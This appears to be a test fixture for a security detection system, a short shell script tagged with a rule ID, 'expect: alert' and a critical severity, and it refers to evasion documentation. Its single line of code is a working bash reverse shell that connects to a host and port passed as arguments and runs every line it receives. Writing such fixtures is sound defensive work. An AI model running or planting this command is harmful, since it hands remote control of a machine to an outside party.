#!/bin/sh
# @file bash-builtins-then-command.sh
# @brief The same bash, until it is asked for a command that is a program.
# @author Santiago Caicedo
#
# source: docs/evasion.md, the same process once it starts a program
# mode: reverse-tcp
# needs: bash
# expect: alert
# rule: R1
# severity: critical

exec bash -c "exec 0<>/dev/tcp/$1/$2 1>&0 2>&0; while read -r line; do eval \"\$line\"; done"
